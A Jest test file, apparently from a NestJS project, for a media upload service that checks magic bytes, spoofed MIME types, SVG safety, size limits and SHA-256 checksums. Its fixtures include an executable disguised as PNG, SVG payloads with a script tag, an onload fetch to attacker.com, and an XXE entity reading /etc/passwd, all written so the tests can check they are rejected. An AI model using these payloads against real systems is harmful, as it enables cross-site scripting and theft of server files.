import { Test, TestingModule } from '@nestjs/testing';
import { BadRequestException } from '@nestjs/common';
import { createHash } from 'crypto';
import { MediaProcessingService } from './media-processing.service';

describe('MediaProcessingService', () => {
  let service: MediaProcessingService;

  beforeEach(async () => {
    const module: TestingModule = await Test.createTestingModule({
      providers: [MediaProcessingService],
    }).compile();

    service = module.get<MediaProcessingService>(MediaProcessingService);
  });

  const createMockFile = (
    buffer: Buffer,
    originalname: string = 'test.png',
    mimetype: string = 'image/png',
  ): Express.Multer.File => ({
    fieldname: 'file',
    originalname,
    encoding: '7bit',
    mimetype,
    size: buffer.length,
    buffer,
    destination: '',
    filename: '',
    path: '',
    stream: null as any,
  });

  describe('Detección de MIME real por Magic Bytes', () => {
    it('debe detectar correctamente el MIME real de una imagen PNG legítima', async () => {
      const pngBuffer = Buffer.alloc(24);
      pngBuffer.write('\x89PNG\r\n\x1a\n', 0, 8, 'binary');
      pngBuffer.writeUInt32BE(100, 16);
      pngBuffer.writeUInt32BE(100, 20);

      const file = createMockFile(pngBuffer, 'banner.png', 'image/png');
      const result = await service.process(file);

      expect(result.mimeType).toBe('image/png');
      expect(result.extension).toBe('png');
      expect(result.widthPx).toBe(100);
      expect(result.heightPx).toBe(100);
    });

    it('debe detectar correctamente un archivo JPEG legítimo', async () => {
      const jpegBuffer = Buffer.from([
        0xff, 0xd8, 0xff, 0xe0, 0x00, 0x10, 0x4a, 0x46, 0x49, 0x46,
      ]);
      const file = createMockFile(jpegBuffer, 'photo.jpg', 'image/jpeg');
      const result = await service.process(file);

      expect(result.mimeType).toBe('image/jpeg');
      expect(result.extension).toBe('jpg');
    });

    it('debe detectar correctamente un documento PDF legítimo', async () => {
      const pdfBuffer = Buffer.from('%PDF-1.7\n%cuerpo del pdf');
      const file = createMockFile(pdfBuffer, 'document.pdf', 'application/pdf');
      const result = await service.process(file);

      expect(result.mimeType).toBe('application/pdf');
      expect(result.extension).toBe('pdf');
    });
  });

  describe('Rechazo de MIME falsificado', () => {
    it('debe rechazar un ejecutable Windows (MZ) renombrado como .png con MIME image/png', async () => {
      const executableBuffer = Buffer.from([
        0x4d, 0x5a, 0x90, 0x00, 0x03, 0x00,
      ]);
      const spoofedFile = createMockFile(
        executableBuffer,
        'malware.png',
        'image/png',
      );

      await expect(service.process(spoofedFile)).rejects.toThrow(
        BadRequestException,
      );
      await expect(service.process(spoofedFile)).rejects.toThrow(
        /formato ejecutable no permitido/i,
      );
    });

    it('debe rechazar un archivo de texto o binario aleatorio falsificado como image/png', async () => {
      const randomTextBuffer = Buffer.from('Esto no es un png valido.');
      const spoofedFile = createMockFile(
        randomTextBuffer,
        'fake.png',
        'image/png',
      );

      await expect(service.process(spoofedFile)).rejects.toThrow(
        BadRequestException,
      );
      await expect(service.process(spoofedFile)).rejects.toThrow(
        /MIME falsificado detectado/i,
      );
    });
  });

  describe('Validación de seguridad en SVG', () => {
    it('debe rechazar un SVG que contenga la etiqueta <script>', async () => {
      const maliciousSvg = Buffer.from(
        '<svg xmlns="http://www.w3.org/2000/svg"><script>alert("XSS")</script></svg>',
      );
      const file = createMockFile(maliciousSvg, 'vector.svg', 'image/svg+xml');

      await expect(service.process(file)).rejects.toThrow(BadRequestException);
      await expect(service.process(file)).rejects.toThrow(
        /etiquetas <script> no permitidas/i,
      );
    });

    it('debe rechazar un SVG que contenga manejadores de eventos inline (onload, onerror, etc.)', async () => {
      const maliciousSvg = Buffer.from(
        '<svg xmlns="http://www.w3.org/2000/svg" onload="fetch(\'http://attacker.com\')"><circle cx="50" cy="50" r="40"/></svg>',
      );
      const file = createMockFile(maliciousSvg, 'xss.svg', 'image/svg+xml');

      await expect(service.process(file)).rejects.toThrow(BadRequestException);
      await expect(service.process(file)).rejects.toThrow(
        /manejadores de eventos en línea/i,
      );
    });

    it('debe rechazar un SVG que contenga entidades externas XML (XXE)', async () => {
      const maliciousSvg = Buffer.from(
        '<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><svg>&xxe;</svg>',
      );
      const file = createMockFile(maliciousSvg, 'xxe.svg', 'image/svg+xml');

      await expect(service.process(file)).rejects.toThrow(BadRequestException);
      await expect(service.process(file)).rejects.toThrow(
        /entidades externas \(XXE\)/i,
      );
    });

    it('debe aceptar un SVG limpio y bien estructurado', async () => {
      const cleanSvg = Buffer.from(
        '<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><rect width="100" height="100" fill="blue"/></svg>',
      );
      const file = createMockFile(cleanSvg, 'logo.svg', 'image/svg+xml');
      const result = await service.process(file);

      expect(result.mimeType).toBe('image/svg+xml');
      expect(result.extension).toBe('svg');
    });
  });

  describe('Validación de límites y buffers corruptos', () => {
    it('debe rechazar archivos que excedan el límite de tamaño configurado', async () => {
      const buffer = Buffer.alloc(1024 * 1024);
      const file = createMockFile(buffer, 'large.jpg', 'image/jpeg');

      await expect(
        service.process(file, { maxSizeBytes: 500 * 1024 }),
      ).rejects.toThrow(BadRequestException);
      await expect(
        service.process(file, { maxSizeBytes: 500 * 1024 }),
      ).rejects.toThrow(/excede el límite permitido/i);
    });

    it('debe rechazar buffers vacíos o archivos nulos', async () => {
      const emptyFile = createMockFile(
        Buffer.alloc(0),
        'empty.png',
        'image/png',
      );

      await expect(service.process(emptyFile)).rejects.toThrow(
        BadRequestException,
      );
      await expect(service.process(emptyFile)).rejects.toThrow(
        /no puede estar vacío/i,
      );
    });
  });

  describe('Cálculo exacto del Checksum SHA-256', () => {
    it('debe calcular con precisión el hash SHA-256 del contenido', async () => {
      const content = 'Contenido binario verificado para hash criptográfico';
      const buffer = Buffer.concat([
        Buffer.from('%PDF-1.7\n'),
        Buffer.from(content),
      ]);
      const expectedHash = createHash('sha256').update(buffer).digest('hex');

      const file = createMockFile(buffer, 'test.pdf', 'application/pdf');
      const result = await service.process(file);

      expect(result.checksumSha256).toBe(expectedHash);
      expect(result.sizeBytes).toBe(buffer.length);
    });
  });
});
